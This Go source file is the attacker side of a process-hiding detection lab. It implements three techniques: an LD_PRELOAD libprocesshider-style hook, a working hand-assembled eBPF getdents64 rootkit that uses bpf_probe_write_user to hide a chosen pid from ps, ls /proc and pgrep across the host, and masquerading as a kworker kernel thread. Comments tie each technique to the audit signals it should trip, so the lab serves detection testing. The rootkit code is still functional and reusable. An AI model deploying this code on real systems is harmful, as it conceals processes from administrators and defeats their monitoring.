// labkit: the "attacker" side of the hiding lab, driven over czt by the
// /ld_preload, /ebpf and /masq slash commands. Every scenario has the same
// three verbs, so a czt exec (one short-lived process per stream) can
// start something that outlives the stream and come back for it later:
//
//	labkit <scenario> start [target]   daemonize, record pids and target in run/
//	labkit <scenario> stop             SIGTERM what start recorded
//	labkit <scenario> status           is it alive, and what does the host see
//
// Scenarios and what their target means:
//
//	preload [comm]  a process carrying LD_PRELOAD=hide.so, the
//	                libprocesshider pattern: every libc reader loaded with
//	                it stops seeing processes named comm. Without a target
//	                a lab-victim process is started and hidden. status shows
//	                ps with and without the hook. Unprivileged.
//	bpf [pid]       an eBPF getdents64 rootkit that hides one pid: the enter
//	                tracepoint stashes the readdir buffer, the exit one
//	                rewrites it with bpf_probe_write_user so the pid's /proc
//	                entry is gone from ps, ls /proc, pgrep and the audit's
//	                own scan, while kill(pid,0) and /proc/<pid> by path still
//	                reach it. Without a target a lab-victim is started and
//	                hidden. status shows the gap. Needs root; the kernel logs
//	                a bpf_probe_write_user warning at load that outlives stop.
//	masq [name]     this process renamed to look like a kernel thread
//	                (default kworker/u8:3). Unprivileged.
//
// `labkit <scenario> run <target>` is the foreground body start daemonizes.
// State lives next to the binary (/tmp/czt-lab/run), which the audit flags
// on purpose. The BPF program is assembled in Go, so the lab builds with
// the Go toolchain alone.
package main

import (
	"bytes"
	"encoding/binary"
	"errors"
	"fmt"
	"os"
	"os/exec"
	"os/signal"
	"path/filepath"
	"strconv"
	"strings"
	"syscall"
	"time"
	"unsafe"

	"github.com/cilium/ebpf"
	"github.com/cilium/ebpf/asm"
	"github.com/cilium/ebpf/link"
	"github.com/cilium/ebpf/rlimit"
	"golang.org/x/sys/unix"
)

const usage = "usage: labkit preload|bpf|masq start [target] | stop | status"

var (
	self, _ = os.Executable()
	labDir  = filepath.Dir(self)
	runDir  = filepath.Join(labDir, "run")
	hideSO  = filepath.Join(labDir, "hide.so")
	victim  = filepath.Join(labDir, "lab-victim")
)

type scenario struct {
	// start spawns the detached processes for target and returns their pids
	// and the resolved target (a "" input may become a lab-victim).
	start func(target string) (pids []int, resolved string, err error)
	// run is the foreground body for daemonized scenarios; nil when start
	// launches other binaries.
	run func(target string) error
	// view prints what the host sees, after the generic alive check.
	view func(target string) error
}

var scenarios = map[string]scenario{
	"preload": {start: startPreload, view: viewPreload},
	"bpf":     {start: startBPF, run: runBPF, view: viewBPF},
	"masq":    {start: startMasq, run: runMasq, view: viewMasq},
}

func main() {
	if len(os.Args) < 3 || len(os.Args) > 4 {
		fmt.Fprintln(os.Stderr, usage)
		os.Exit(2)
	}
	name, verb := os.Args[1], os.Args[2]
	target := ""
	if len(os.Args) == 4 {
		target = os.Args[3]
	}
	sc, ok := scenarios[name]
	if !ok {
		fmt.Fprintln(os.Stderr, usage)
		os.Exit(2)
	}
	var err error
	switch {
	case verb == "start":
		err = start(name, sc, target)
	case verb == "stop" && target == "":
		err = stop(name)
	case verb == "status" && target == "":
		err = status(name, sc)
	case verb == "run" && sc.run != nil:
		err = sc.run(target)
	default:
		fmt.Fprintln(os.Stderr, usage)
		os.Exit(2)
	}
	if err != nil {
		fmt.Fprintln(os.Stderr, "labkit:", err)
		os.Exit(1)
	}
}

// --- generic verbs ---------------------------------------------------------

func pidFile(name string) string    { return filepath.Join(runDir, name+".pid") }
func logFile(name string) string    { return filepath.Join(runDir, name+".log") }
func targetFile(name string) string { return filepath.Join(runDir, name+".target") }

func readPIDs(name string) []int {
	b, err := os.ReadFile(pidFile(name))
	if err != nil {
		return nil
	}
	var pids []int
	for _, f := range strings.Fields(string(b)) {
		if n, err := strconv.Atoi(f); err == nil {
			pids = append(pids, n)
		}
	}
	return pids
}

func readTarget(name string) string {
	b, _ := os.ReadFile(targetFile(name))
	return strings.TrimSpace(string(b))
}

func alive(pid int) bool {
	err := unix.Kill(pid, 0)
	return err == nil || errors.Is(err, unix.EPERM)
}

func livePIDs(name string) []int {
	var out []int
	for _, pid := range readPIDs(name) {
		if alive(pid) {
			out = append(out, pid)
		}
	}
	return out
}

func start(name string, sc scenario, target string) error {
	if live := livePIDs(name); len(live) > 0 {
		return fmt.Errorf("%s already running: pids %v (stop it first)", name, live)
	}
	if err := os.MkdirAll(runDir, 0o755); err != nil {
		return err
	}
	pids, resolved, err := sc.start(target)
	if err != nil {
		return err
	}
	var b strings.Builder
	for _, pid := range pids {
		fmt.Fprintf(&b, "%d\n", pid)
	}
	if err := os.WriteFile(pidFile(name), []byte(b.String()), 0o644); err != nil {
		return err
	}
	if err := os.WriteFile(targetFile(name), []byte(resolved+"\n"), 0o644); err != nil {
		return err
	}
	// Give daemons a moment to fail at startup (bpf without root) so the
	// error is reported here and not on the next status.
	time.Sleep(300 * time.Millisecond)
	if sc.run != nil && len(livePIDs(name)) == 0 {
		log, _ := os.ReadFile(logFile(name))
		os.Remove(pidFile(name))
		os.Remove(targetFile(name))
		return fmt.Errorf("%s exited at startup: %s", name, strings.TrimSpace(string(log)))
	}
	fmt.Printf("%s started: pids %v target=%q\n", name, pids, resolved)
	return nil
}

func stop(name string) error {
	pids := readPIDs(name)
	if len(pids) == 0 {
		fmt.Printf("%s: not running\n", name)
		return nil
	}
	for _, pid := range pids {
		if alive(pid) {
			unix.Kill(pid, unix.SIGTERM)
		}
	}
	deadline := time.Now().Add(2 * time.Second)
	for time.Now().Before(deadline) && len(livePIDs(name)) > 0 {
		time.Sleep(50 * time.Millisecond)
	}
	for _, pid := range livePIDs(name) {
		unix.Kill(pid, unix.SIGKILL)
	}
	os.Remove(pidFile(name))
	os.Remove(targetFile(name))
	fmt.Printf("%s stopped: pids %v\n", name, pids)
	return nil
}

func status(name string, sc scenario) error {
	pids := readPIDs(name)
	if len(pids) == 0 {
		fmt.Printf("%s: not running\n", name)
		return nil
	}
	target := readTarget(name)
	for _, pid := range pids {
		state := "alive"
		if !alive(pid) {
			state = "gone"
		}
		comm, _ := os.ReadFile(fmt.Sprintf("/proc/%d/comm", pid))
		fmt.Printf("%s: pid %d %s %s target=%q\n", name, pid, strings.TrimSpace(string(comm)), state, target)
	}
	return sc.view(target)
}

// spawn starts argv detached: own session, stdio on /dev/null or a log, so
// the czt exec that called us can end without taking it along.
func spawn(argv []string, env []string, log string) (int, error) {
	cmd := exec.Command(argv[0], argv[1:]...)
	cmd.Env = env
	cmd.Dir = "/"
	cmd.SysProcAttr = &syscall.SysProcAttr{Setsid: true}
	if log != "" {
		f, err := os.OpenFile(log, os.O_WRONLY|os.O_CREATE|os.O_TRUNC, 0o644)
		if err != nil {
			return 0, err
		}
		defer f.Close()
		cmd.Stdout, cmd.Stderr = f, f
	}
	if err := cmd.Start(); err != nil {
		return 0, err
	}
	pid := cmd.Process.Pid
	cmd.Process.Release()
	return pid, nil
}

// daemonize starts `labkit <name> run <target>` detached and waits briefly so
// a program that fails at load (bpf without root) is reported now, not later.
func daemonize(name, target string) (int, error) {
	pid, err := spawn([]string{self, name, "run", target}, os.Environ(), logFile(name))
	if err != nil {
		return 0, err
	}
	time.Sleep(300 * time.Millisecond)
	if !alive(pid) {
		log, _ := os.ReadFile(logFile(name))
		return 0, fmt.Errorf("%s exited at startup: %s", name, strings.TrimSpace(string(log)))
	}
	return pid, nil
}

func checkPID(target string) error {
	if target == "" {
		return nil
	}
	pid, err := strconv.Atoi(target)
	if err != nil || pid <= 0 {
		return fmt.Errorf("target must be a pid, got %q", target)
	}
	if !alive(pid) {
		return fmt.Errorf("pid %d is not running", pid)
	}
	return nil
}

// --- preload ---------------------------------------------------------------

// startPreload launches a process that carries the hook, configured to
// hide comm. The hook only matters to libc readers, so the carrier is a
// plain dynamic sleep: it has LD_PRELOAD in environ and hide.so in maps,
// which is what the audit keys on. With no target a lab-victim is started
// to be the hidden one. Nothing is written to /etc/ld.so.preload.
func startPreload(comm string) ([]int, string, error) {
	if _, err := os.Stat(hideSO); err != nil {
		return nil, "", fmt.Errorf("%w (run lab.sh)", err)
	}
	var pids []int
	if comm == "" {
		v, err := spawn([]string{victim, "infinity"}, nil, "")
		if err != nil {
			return nil, "", err
		}
		pids = append(pids, v)
		comm = "lab-victim"
	} else if len(comm) > 15 || strings.ContainsAny(comm, " /") {
		return nil, "", fmt.Errorf("target must be a comm (15 chars max, as in /proc/<pid>/comm), got %q", comm)
	} else if ps, _ := ps(comm, nil); ps == "" {
		return nil, "", fmt.Errorf("no process with comm %q on this host", comm)
	}
	c, err := spawn([]string{"/usr/bin/sleep", "infinity"}, []string{"LD_PRELOAD=" + hideSO, "HIDE_COMM=" + comm}, "")
	if err != nil {
		for _, pid := range pids {
			unix.Kill(pid, unix.SIGKILL)
		}
		return nil, "", err
	}
	fmt.Printf("hiding comm=%s from libc readers loaded with hide.so\n", comm)
	return append(pids, c), comm, nil
}

// viewPreload runs ps twice, with and without the hook, and shows what each
// one lists for the target. ps goes through libc readdir, so the hooked run
// comes back empty while the process is right there.
func viewPreload(comm string) error {
	if comm == "" {
		comm = "lab-victim"
	}
	plain, err := ps(comm, nil)
	if err != nil {
		return err
	}
	hooked, err := ps(comm, []string{"LD_PRELOAD=" + hideSO, "HIDE_COMM=" + comm})
	if err != nil {
		return err
	}
	fmt.Printf("  ps -C %-16s                    : %s\n", comm, orNothing(plain))
	fmt.Printf("  LD_PRELOAD=hide.so ps -C %-16s : %s\n", comm, orNothing(hooked))
	return nil
}

func ps(comm string, env []string) (string, error) {
	cmd := exec.Command("/usr/bin/ps", "-C", comm, "-o", "pid=,comm=")
	cmd.Env = env
	var out bytes.Buffer
	cmd.Stdout = &out
	err := cmd.Run()
	var exitErr *exec.ExitError
	if err != nil && !errors.As(err, &exitErr) { // ps exits 1 when nothing matches
		return "", err
	}
	return strings.Join(strings.Fields(out.String()), " "), nil
}

func orNothing(s string) string {
	if s == "" {
		return "(nothing)"
	}
	return s
}

// --- bpf: faithful getdents64 hiding ---------------------------------------
//
// A real eBPF rootkit (ebpfkit, TripleCross, the "bad-bpf" pattern) hides a
// directory entry by rewriting the buffer the kernel just filled, with
// bpf_probe_write_user. labkit does exactly that, scoped to one pid:
//
//	enter sys_enter_getdents64: stash the caller's dirp buffer by pid_tgid.
//	exit  sys_exit_getdents64:  walk the records, and when d_name equals the
//	      target pid (the decimal name of /proc/<pid>), add that record's
//	      d_reclen to the previous record's d_reclen so readdir steps over
//	      it. The entry -- and the process -- vanishes from ls /proc, ps,
//	      top, pgrep and the audit's own /proc scan; kill(pid,0) and
//	      /proc/<pid> by path still work, which is precisely what the audit's
//	      hiddenPIDs keys on. bpf_probe_write_user makes the kernel log its
//	      taint warning at load, which kernelLog and bpfPrograms flag.
//
// The two programs share a hash map (dirp by pid_tgid). The target name and a
// length mask are baked into the exit program as immediates at build time, so
// the match is one masked 64-bit equality and no second map is needed.

const (
	direntReclenOff = 16 // offsetof(struct linux_dirent64, d_reclen)
	direntNameOff   = 19 // offsetof(struct linux_dirent64, d_name)
	enterBufArgOff  = 24 // trace_event_raw_sys_enter: ent(8)+id(8)+args[1]
	exitRetOff      = 16 // trace_event_raw_sys_exit:  ent(8)+id(8)+ret
	// walkMax caps dirents scanned per getdents64 return. The verifier walks
	// a bounded loop iteration by iteration, so this trades coverage for load
	// time; 512 covers a /proc of ~500 processes and stays well under the
	// 1M-instruction complexity limit (1024 does not).
	walkMax    = 512
	reclenMask = 0xffff
)

// nameKey packs up to 7 ASCII digits of the pid plus the NUL terminator into a
// little-endian u64, with a mask covering exactly those len+1 bytes, so a
// single (name8 & mask) == key distinguishes a full-name match from a prefix.
func nameKey(pid int) (key, mask uint64, err error) {
	s := strconv.Itoa(pid)
	if len(s) > 7 {
		return 0, 0, fmt.Errorf("pid %d has too many digits to match in 8 bytes", pid)
	}
	var b [8]byte
	copy(b[:], s) // b[len(s)] stays 0: the NUL we also match on
	key = binary.LittleEndian.Uint64(b[:])
	mask = (uint64(1) << (8 * uint(len(s)+1))) - 1
	return key, mask, nil
}

// buildEnter stashes getdents64's buffer pointer (arg 1) keyed by pid_tgid.
func buildEnter(fd int) asm.Instructions {
	return asm.Instructions{
		asm.LoadMem(asm.R6, asm.R1, enterBufArgOff, asm.DWord), // r6 = dirp
		asm.FnGetCurrentPidTgid.Call(),                         // r0 = pid_tgid
		asm.StoreMem(asm.RFP, -8, asm.R0, asm.DWord),           // key
		asm.StoreMem(asm.RFP, -16, asm.R6, asm.DWord),          // value = dirp
		asm.LoadMapPtr(asm.R1, fd),
		asm.Mov.Reg(asm.R2, asm.RFP), asm.Add.Imm(asm.R2, -8),
		asm.Mov.Reg(asm.R3, asm.RFP), asm.Add.Imm(asm.R3, -16),
		asm.Mov.Imm(asm.R4, 0), // BPF_ANY
		asm.FnMapUpdateElem.Call(),
		asm.Mov.Imm(asm.R0, 0),
		asm.Return(),
	}
}

// buildExit walks the filled buffer and merges the target record into its
// predecessor. Stack: -8 key, -16 bpos, -24 iter, -32 name8, -40 reclen,
// -48 newlen. Callee-saved regs hold the loop invariants across helper calls:
// r6 ret, r7 dirp, r8 prev dirent ptr (0 = none), r9 target key.
func buildExit(fd int, key, mask uint64) asm.Instructions {
	return asm.Instructions{
		asm.LoadMem(asm.R6, asm.R1, exitRetOff, asm.DWord), // r6 = ret (bytes)
		asm.JSLE.Imm(asm.R6, 0, "ret0"),
		asm.FnGetCurrentPidTgid.Call(),
		asm.StoreMem(asm.RFP, -8, asm.R0, asm.DWord),
		asm.LoadMapPtr(asm.R1, fd),
		asm.Mov.Reg(asm.R2, asm.RFP), asm.Add.Imm(asm.R2, -8),
		asm.FnMapLookupElem.Call(),
		asm.JEq.Imm(asm.R0, 0, "ret0"),
		asm.LoadMem(asm.R7, asm.R0, 0, asm.DWord), // r7 = dirp base
		asm.LoadImm(asm.R9, int64(key), asm.DWord),
		asm.Mov.Imm(asm.R0, 0),
		asm.StoreMem(asm.RFP, -16, asm.R0, asm.DWord), // bpos = 0
		asm.StoreMem(asm.RFP, -24, asm.R0, asm.DWord), // iter = 0
		asm.Mov.Imm(asm.R8, 0),                        // prev = none

		// loop head: bound by iter and by bpos < ret
		asm.LoadMem(asm.R1, asm.RFP, -24, asm.DWord).WithSymbol("loop"),
		asm.JGE.Imm(asm.R1, walkMax, "done"),
		asm.LoadMem(asm.R2, asm.RFP, -16, asm.DWord),
		asm.JSGE.Reg(asm.R2, asm.R6, "done"),

		// reclen = *(u16)(dirp + bpos + 16); read 8 so the slot is initialized
		asm.Mov.Reg(asm.R1, asm.RFP), asm.Add.Imm(asm.R1, -40),
		asm.Mov.Imm(asm.R2, 8),
		asm.Mov.Reg(asm.R3, asm.R7),
		asm.LoadMem(asm.R4, asm.RFP, -16, asm.DWord),
		asm.Add.Reg(asm.R3, asm.R4), asm.Add.Imm(asm.R3, direntReclenOff),
		asm.FnProbeReadUser.Call(),
		asm.LoadMem(asm.R0, asm.RFP, -40, asm.DWord),
		asm.And.Imm(asm.R0, reclenMask),
		asm.JEq.Imm(asm.R0, 0, "done"), // malformed; stop

		// name8 = *(u64)(dirp + bpos + 19)
		asm.Mov.Reg(asm.R1, asm.RFP), asm.Add.Imm(asm.R1, -32),
		asm.Mov.Imm(asm.R2, 8),
		asm.Mov.Reg(asm.R3, asm.R7),
		asm.LoadMem(asm.R4, asm.RFP, -16, asm.DWord),
		asm.Add.Reg(asm.R3, asm.R4), asm.Add.Imm(asm.R3, direntNameOff),
		asm.FnProbeReadUser.Call(),
		asm.LoadMem(asm.R0, asm.RFP, -32, asm.DWord),
		asm.LoadImm(asm.R1, int64(mask), asm.DWord),
		asm.And.Reg(asm.R0, asm.R1),
		asm.JNE.Reg(asm.R0, asm.R9, "skip"), // not the target
		asm.JEq.Imm(asm.R8, 0, "skip"),      // no previous entry to extend

		// hide cur: prev->d_reclen += cur->d_reclen
		asm.Mov.Reg(asm.R1, asm.RFP), asm.Add.Imm(asm.R1, -48),
		asm.Mov.Imm(asm.R2, 8),
		asm.Mov.Reg(asm.R3, asm.R8), asm.Add.Imm(asm.R3, direntReclenOff),
		asm.FnProbeReadUser.Call(),
		asm.LoadMem(asm.R1, asm.RFP, -48, asm.DWord), asm.And.Imm(asm.R1, reclenMask),
		asm.LoadMem(asm.R2, asm.RFP, -40, asm.DWord), asm.And.Imm(asm.R2, reclenMask),
		asm.Add.Reg(asm.R1, asm.R2),
		asm.StoreMem(asm.RFP, -48, asm.R1, asm.DWord),
		asm.Mov.Reg(asm.R1, asm.R8), asm.Add.Imm(asm.R1, direntReclenOff),
		asm.Mov.Reg(asm.R2, asm.RFP), asm.Add.Imm(asm.R2, -48),
		asm.Mov.Imm(asm.R3, 2),
		asm.FnProbeWriteUser.Call(),

		// skip: advance unconditionally, so the loop-carried state (prev=cur,
		// bpos, iter) never depends on the match. That lets the verifier prune
		// and the walk scale; it is safe because only one pid name ever matches
		// in a /proc listing, so prev is never a hidden entry.
		asm.Mov.Reg(asm.R8, asm.R7).WithSymbol("skip"),
		asm.LoadMem(asm.R4, asm.RFP, -16, asm.DWord),
		asm.Add.Reg(asm.R8, asm.R4),
		asm.LoadMem(asm.R1, asm.RFP, -16, asm.DWord),
		asm.LoadMem(asm.R2, asm.RFP, -40, asm.DWord), asm.And.Imm(asm.R2, reclenMask),
		asm.Add.Reg(asm.R1, asm.R2),
		asm.StoreMem(asm.RFP, -16, asm.R1, asm.DWord),
		asm.LoadMem(asm.R1, asm.RFP, -24, asm.DWord),
		asm.Add.Imm(asm.R1, 1),
		asm.StoreMem(asm.RFP, -24, asm.R1, asm.DWord),
		asm.Ja.Label("loop"),

		// done: drop the per-call buffer entry
		asm.LoadMapPtr(asm.R1, fd).WithSymbol("done"),
		asm.Mov.Reg(asm.R2, asm.RFP), asm.Add.Imm(asm.R2, -8),
		asm.FnMapDeleteElem.Call(),
		asm.Mov.Imm(asm.R0, 0).WithSymbol("ret0"),
		asm.Return(),
	}
}

// startBPF hides one pid. With no target it starts a lab-victim to be the
// hidden one, like preload. It returns the daemon and (when started) the
// victim pids, and the resolved pid as the target.
func startBPF(target string) ([]int, string, error) {
	var pids []int
	if target == "" {
		v, err := spawn([]string{victim, "infinity"}, nil, "")
		if err != nil {
			return nil, "", err
		}
		pids = append(pids, v)
		target = strconv.Itoa(v)
	} else if err := checkPID(target); err != nil {
		return nil, "", err
	}
	d, err := daemonize("bpf", target)
	if err != nil {
		for _, p := range pids {
			unix.Kill(p, unix.SIGKILL)
		}
		return nil, "", err
	}
	return append(pids, d), target, nil
}

// runBPF loads the enter/exit programs, attaches both getdents64 tracepoints
// and holds them until stopped. Hiding is host-wide (any getdents64), scoped
// by name to the one target pid.
func runBPF(target string) error {
	pid, err := strconv.Atoi(target)
	if err != nil || pid <= 0 {
		return fmt.Errorf("bpf run needs a pid target, got %q", target)
	}
	key, mask, err := nameKey(pid)
	if err != nil {
		return err
	}
	if err := rlimit.RemoveMemlock(); err != nil {
		return err
	}
	buffs, err := ebpf.NewMap(&ebpf.MapSpec{
		Name: "lab_buffs", Type: ebpf.Hash, KeySize: 8, ValueSize: 8, MaxEntries: 1024,
	})
	if err != nil {
		return fmt.Errorf("map: %w (root?)", err)
	}
	defer buffs.Close()

	enter, err := ebpf.NewProgram(&ebpf.ProgramSpec{
		Name: "lab_gd_enter", Type: ebpf.TracePoint, License: "GPL", Instructions: buildEnter(buffs.FD()),
	})
	if err != nil {
		return fmt.Errorf("load enter: %w", err)
	}
	defer enter.Close()
	exit, err := ebpf.NewProgram(&ebpf.ProgramSpec{
		Name: "lab_gd_exit", Type: ebpf.TracePoint, License: "GPL", Instructions: buildExit(buffs.FD(), key, mask),
	})
	if err != nil {
		return fmt.Errorf("load exit: %w", err)
	}
	defer exit.Close()

	le, err := link.Tracepoint("syscalls", "sys_enter_getdents64", enter, nil)
	if err != nil {
		return fmt.Errorf("attach enter: %w", err)
	}
	defer le.Close()
	lx, err := link.Tracepoint("syscalls", "sys_exit_getdents64", exit, nil)
	if err != nil {
		return fmt.Errorf("attach exit: %w", err)
	}
	defer lx.Close()

	fmt.Printf("hiding pid %d from getdents64 (readdir) host-wide via bpf_probe_write_user\n", pid)
	fmt.Println("the kernel just logged: '... is installing a program with bpf_probe_write_user helper that may corrupt user memory!'")

	stop := make(chan os.Signal, 1)
	signal.Notify(stop, syscall.SIGINT, syscall.SIGTERM)
	tick := time.NewTicker(5 * time.Second)
	defer tick.Stop()
	for {
		select {
		case <-stop:
			fmt.Println("unloaded; the dmesg line stays")
			return nil
		case <-tick.C:
			if !alive(pid) {
				fmt.Printf("target pid %d gone; unloading\n", pid)
				return nil
			}
			fmt.Printf("still hiding pid %d\n", pid)
		}
	}
}

// viewBPF shows the hide from the host's side: the target is alive for the
// kernel (kill(pid,0)) and reachable by path (/proc/<pid>/comm), but gone from
// a readdir-based enumeration (ps -e). That gap is exactly hiddenPIDs'
// finding.
func viewBPF(target string) error {
	pid, err := strconv.Atoi(target)
	if err != nil {
		return fmt.Errorf("no pid target recorded")
	}
	comm, perr := os.ReadFile(fmt.Sprintf("/proc/%d/comm", pid))
	out, _ := exec.Command("/usr/bin/ps", "-e", "-o", "pid=,comm=").Output()
	listed := ""
	for _, line := range strings.Split(string(out), "\n") {
		if f := strings.Fields(line); len(f) > 0 && f[0] == target {
			listed = strings.Join(f, " ")
		}
	}
	fmt.Printf("  kill(pid %d, 0) alive              : %v\n", pid, alive(pid))
	if perr == nil {
		fmt.Printf("  /proc/%d/comm (by path)            : %s\n", pid, strings.TrimSpace(string(comm)))
	} else {
		fmt.Printf("  /proc/%d/comm (by path)            : %v\n", pid, perr)
	}
	fmt.Printf("  ps -e (readdir /proc) for pid %-5d : %s\n", pid, orNothing(listed))
	return nil
}

// --- masq ------------------------------------------------------------------

// startMasq daemonizes a process that renames itself to a kernel-thread comm
// (default kworker/u8:3).
func startMasq(target string) ([]int, string, error) {
	if target == "" {
		target = "kworker/u8:3"
	}
	pid, err := daemonize("masq", target)
	if err != nil {
		return nil, "", err
	}
	return []int{pid}, target, nil
}

// runMasq makes `ps` show a kernel-thread name. comm, cmdline and the exe
// path all lie in user space; PPid does not, and that is what the audit
// keys on.
func runMasq(name string) error {
	if name == "" {
		name = "kworker/u8:3"
	}
	comm := append([]byte(name), 0)
	if err := unix.Prctl(unix.PR_SET_NAME, uintptr(unsafe.Pointer(&comm[0])), 0, 0, 0); err != nil {
		return err
	}
	fmt.Printf("pid %d now has comm=%s, exe=%s, ppid=%d; sleeping\n", os.Getpid(), name, self, os.Getppid())
	stop := make(chan os.Signal, 1)
	signal.Notify(stop, syscall.SIGINT, syscall.SIGTERM)
	<-stop
	return nil
}

func viewMasq(string) error {
	for _, pid := range livePIDs("masq") {
		status, err := os.ReadFile(fmt.Sprintf("/proc/%d/status", pid))
		if err != nil {
			return err
		}
		for _, line := range strings.Split(string(status), "\n") {
			if strings.HasPrefix(line, "Name:") || strings.HasPrefix(line, "PPid:") {
				fmt.Printf("  %s\n", strings.Join(strings.Fields(line), " "))
			}
		}
	}
	return nil
}
